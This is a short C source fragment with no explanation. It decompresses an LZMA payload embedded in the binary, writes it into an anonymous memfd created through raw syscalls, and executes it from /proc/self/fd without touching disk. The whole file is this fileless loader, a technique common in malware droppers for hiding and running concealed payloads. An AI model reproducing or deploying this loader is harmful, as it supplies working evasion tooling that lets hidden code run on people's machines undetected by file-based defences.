typedef unsigned char u8; typedef unsigned long long u64; typedef unsigned long sz;
extern int lzma_stream_buffer_decode(u64*,unsigned,const void*,const u8*,sz*,sz,u8*,sz*,sz);
extern char **envp;
extern u8 _binary_build_payload_start[];
extern u8 _binary_build_payload_end[];
extern long sc(long,long,long,long,long,long,long);

static char path[32]="/proc/self/fd/3";
int decode(void){
  u64 m=(u64)-1; sz ip=0,op=0;
  unsigned char *o=(unsigned char*)sc(9,0,16000,3,0x22,-1,0);
  lzma_stream_buffer_decode(&m,0,0,_binary_build_payload_start,&ip,
      (sz)(_binary_build_payload_end-_binary_build_payload_start),o,&op,16000);
  long fd=sc(319,(long)"m",0,0,0,0,0);
  sc(1,fd,(long)o,op,0,0,0);
  path[14]='0'+fd;
  char *a[2]={path,0};
  sc(59,(long)path,(long)a,(long)envp,0,0,0);
  return 1;
}
